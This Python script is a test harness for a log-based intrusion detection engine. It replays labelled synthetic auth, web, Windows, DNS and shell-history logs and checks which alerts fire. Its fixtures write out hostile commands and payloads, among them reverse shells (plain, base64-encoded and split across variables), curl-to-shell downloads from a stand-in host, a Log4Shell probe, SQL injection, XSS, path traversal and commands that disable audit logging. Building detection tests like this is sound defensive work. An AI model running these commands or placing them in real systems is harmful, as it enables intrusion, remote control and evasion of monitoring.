#!/usr/bin/env python3
"""AlarmCheck: replay labelled logs through the engine and print what was caught.

    python alarmcheck/run.py
"""
import os
import sys
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, 'validation'))
import logging  # noqa: E402
import test_harness as engine  # noqa: E402

logging.disable(logging.CRITICAL)


def ssh(i, ip, ok=False):
    verb = 'Accepted' if ok else 'Failed'
    return f'Dec 23 10:{i // 60:02d}:{i % 60:02d} lab sshd[1]: {verb} password for root from {ip} port {40000 + i} ssh2'


def web(i, uri, status=200, ip='203.0.113.9'):
    return f'{ip} - - [23/Dec/2026:10:00:{i % 60:02d} +0000] "GET {uri} HTTP/1.1" {status} 512 "-" "Mozilla/5.0"'


def win(event, **data):
    body = ''.join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items())
    return ('<?xml version="1.0"?><Events><Event><System>'
            f'<EventID>{event}</EventID><TimeCreated SystemTime="2026-12-23T10:00:00Z"/><Computer>PC1</Computer>'
            f'</System><EventData>{body}</EventData></Event></Events>')


def dns(names):
    import json
    return '\n'.join(json.dumps({'ts': 1000 + i, 'id.orig_h': '10.0.0.9', 'service': 'dns',
                                 'rcode_name': 'NOERROR', 'query': n}) for i, n in enumerate(names))


def rand(i):
    import hashlib
    return hashlib.sha256(str(i).encode()).hexdigest()[:40]


L = '\n'.join
# (name, file, content, detections that must fire; empty set means stay silent)
CASES = [
    ('Brute force from one address', 'auth.log', L(ssh(i, '203.0.113.5') for i in range(20)), {'ssh_brute_force'}),
    ('40 addresses, one failure each', 'auth.log', L(ssh(i, f'198.51.100.{i + 1}') for i in range(40)), {'password_spray'}),
    ('Failures, then a successful login', 'auth.log', L([ssh(i, '203.0.113.5') for i in range(8)] + [ssh(9, '203.0.113.5', True)]), {'compromised_login'}),
    ('SQL injection in web log', 'access.log', web(1, "/item?id=1%27%20UNION%20SELECT%20password%20FROM%20users--"), {'sql_injection'}),
    ('Double-encoded path traversal', 'access.log', web(1, '/f?p=%252e%252e%252f%252e%252e%252fetc%252fpasswd'), {'path_traversal'}),
    ('Script injection', 'access.log', web(1, '/s?q=%3Cscript%3Ealert(1)%3C/script%3E'), {'xss'}),
    ('Log4Shell probe', 'access.log', web(1, '/?x=${jndi:ldap://bad.example/a}'), {'log4shell'}),
    ('Reverse shell in a text log', 'history.txt', '2026-12-23T10:00:00Z 10.0.0.4 ran bash -i >& /dev/tcp/203.0.113.7/4444 0>&1', {'reverse_shell'}),
    ('Download piped to shell', 'history.txt', '2026-12-23T10:00:00Z 10.0.0.4 ran curl http://bad.example/i.sh | sh', {'download_execute'}),
    ('Windows security log cleared', 'events.xml', win(1102, SubjectUserName='bob'), {'audit_log_cleared'}),
    ('Windows account created', 'events.xml', win(4720, SubjectUserName='bob', TargetUserName='x'), {'account_created'}),
    ('Encoded PowerShell', 'events.xml', win(4688, SubjectUserName='bob', NewProcessName='powershell.exe', CommandLine='powershell.exe -enc ' + 'QQBB' * 10), {'encoded_powershell'}),
    ('DNS tunnelling', 'dns.json', dns(f'{rand(i)}.t.bad.example' for i in range(25)), {'dns_tunneling'}),
    ('One malware beacon', 'cap.json', '{"ts":1766000000,"id.orig_h":"10.0.0.6","pcap_event":"malware_beacon","malware_name":"STRRAT"}', {'malware_beacon'}),
    ('Suricata web errors with ISO time', 'eve.json', L('{"timestamp":"2026-12-23T10:00:0%d+0000","event_type":"http","src_ip":"203.0.113.6","dest_ip":"10.0.0.1","http":{"status":404,"url":"/p%d"}}' % (i, i) for i in range(9)), {'http_error'}),
    ('Zip download errors are not malware', 'cap.json', L('{"ts":%d,"id.orig_h":"10.0.0.8","pcap_event":"malware_beacon","malware_name":"Astaroth","malware_confidence":"Weak Heuristic"}' % (1766000000 + i) for i in range(6)), set()),
    ('Spray from only 6 addresses', 'auth.log', L(ssh(i, f'198.51.100.{i + 1}') for i in range(6)), {'password_spray'}),
    ('SQL injection split by inline comments', 'access.log', web(1, '/i?id=1%20UN/**/ION%20SEL/**/ECT%201'), {'sql_injection'}),
    ('Base64-hidden command', 'history.txt', 'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xLjIuMy40LzQ0NDQ= | base64 -d | bash', {'reverse_shell'}),
    ('Logging switched off with auditpol', 'events.xml', win(4688, SubjectUserName='bob', NewProcessName='auditpol.exe', CommandLine='auditpol.exe /set /category:"Logon/Logoff" /success:disable'), {'logging_disabled'}),
    ('Command run on another computer', 'events.xml', win(4688, SubjectUserName='bob', NewProcessName='wmic.exe', CommandLine='wmic.exe /node:PC2 process call create "cmd.exe /c whoami"'), {'remote_execution'}),
    ('Unknown program reading lsass', 'events.xml', win(10, SourceImage='C:\\Users\\bob\\x.exe', TargetImage='C:\\Windows\\System32\\lsass.exe', GrantedAccess='0x1010'), {'lsass_access'}),
    # Ordinary activity: any alert here is a false alarm.
    ('Normal: people mistyping, then logging in', 'auth.log', L(line for i in range(12) for line in (ssh(i * 2, f'10.0.0.{i + 1}'), ssh(i * 2 + 1, f'10.0.0.{i + 1}', True))), set()),
    ('Normal: Windows admin logon', 'events.xml', win(4672, SubjectUserName='SYSTEM'), set()),
    ('Normal: reading about hacking tools', 'access.log', L([web(1, '/wiki/Mimikatz'), web(2, '/docs/sleep(8)-hours')]), set()),
    ('Normal: build log with relative paths', 'build.log', 'gcc -c ../../src/main.c -o main.o', set()),
    ('Normal: one login', 'auth.log', ssh(0, '10.0.0.2', True), set()),
    ('Normal: two typos, then login', 'auth.log', L([ssh(0, '10.0.0.2'), ssh(1, '10.0.0.2'), ssh(2, '10.0.0.2', True)]), set()),
    ('Normal: browsing', 'access.log', L(web(i, p) for i, p in enumerate(['/', '/about', '/blog/how-to-select-a-union', '/search?q=drop+shipping', '/docs/script-writing'])), set()),
    ('Normal: antivirus reading lsass', 'events.xml', win(10, SourceImage='C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe', TargetImage='C:\\Windows\\System32\\lsass.exe', GrantedAccess='0x1010'), set()),
    ('Normal: DNS lookups', 'dns.json', dns(f'www{i}.example.com' for i in range(30)), set()),
    ('Slow spray from 6 addresses over a day', 'auth.log', L(f'Dec 23 {i * 3:02d}:00:00 lab sshd[{i + 1}]: Failed password for root from 198.51.100.{i + 1} port 4000 ssh2' for i in range(6)), {'password_spray'}),
    ('Command hidden by splitting variables', 'history.txt', 'a=/dev/t; b=cp/1.2.3.4/4444; bash -i >& $a$b 0>&1', {'reverse_shell'}),
    ('Cobalt Strike default pipe', 'sysmon.json', '{"EventID":17,"Channel":"Microsoft-Windows-Sysmon/Operational","Hostname":"ws5","PipeName":"\\\\MSSE-1a2-server","Image":"C:\\\\x.exe"}', {'cobalt_strike_pipe'}),
    ('Qakbot loader command', 'win.json', '{"EventID":4688,"Channel":"Security","Hostname":"ws5","SubjectUserName":"ana","NewProcessName":"C:\\\\Windows\\\\System32\\\\rundll32.exe","CommandLine":"rundll32 C:\\\\ProgramData\\\\1.dll,Wind"}', {'malware_trace'}),
    ('Regular check-ins to one address', 'conn.json', L('{"ts":%d,"id.orig_h":"10.0.0.8","id.resp_h":"203.0.113.9","id.resp_p":443,"pcap_event":"syn"}' % (1000000 + i * 60) for i in range(30)), {'regular_checkins'}),
    ('Normal: browsing one site', 'conn.json', L('{"ts":%d,"id.orig_h":"10.0.0.8","id.resp_h":"203.0.113.9","id.resp_p":443,"pcap_event":"syn"}' % (1000000 + i * i * 7 % 5000) for i in range(30)), set()),
    ('Normal: six people mistype once', 'auth.log', L(f'Dec 23 {i * 3:02d}:00:00 lab sshd[{i + 1}]: Failed password for user{i} from 192.168.1.{i + 1} port 4000 ssh2' for i in range(6)), set()),
]
# Attacks the engine is known not to catch yet. Reported, never hidden.
GAPS = [
    ('Slow guessing, a new user name each time', 'auth.log', L(f'Dec 23 {i * 3:02d}:00:00 lab sshd[{i + 1}]: Failed password for user{i} from 198.51.100.{i + 1} port 4000 ssh2' for i in range(6)), {'password_spray'}),
    ('Command hidden as hex codes', 'history.txt', "$(printf '\\x63\\x75\\x72\\x6c') http://1.2.3.4/x | $(printf '\\x73\\x68')", {'download_execute'}),
]


def detect(filename, content):
    with tempfile.TemporaryDirectory() as folder:
        path = os.path.join(folder, filename)
        with open(path, 'w', encoding='utf-8') as handle:
            handle.write(content + '\n')
        return {a['detection_type'] for a in engine.evaluate_rules(engine.parse_log(path))}


def main():
    failed = 0
    for name, filename, content, expected in CASES:
        got = detect(filename, content)
        ok = expected <= got if expected else not got
        failed += not ok
        status = ('CAUGHT' if expected else 'QUIET') if ok else ('MISSED' if expected else 'FALSE ALARM')
        print(f'{status:12} {name}' + ('' if ok else f'  -> {sorted(got)}'))
    print('\nKnown gaps')
    for name, filename, content, expected in GAPS:
        print(f"{'CAUGHT' if expected <= detect(filename, content) else 'MISSED':12} {name}")
    attacks = sum(bool(c[3]) for c in CASES)
    print(f'\n{len(CASES) - failed}/{len(CASES)} labelled cases behaved as expected ({attacks} attacks, {len(CASES) - attacks} normal).')
    return 1 if failed else 0


if __name__ == '__main__':
    sys.exit(main())
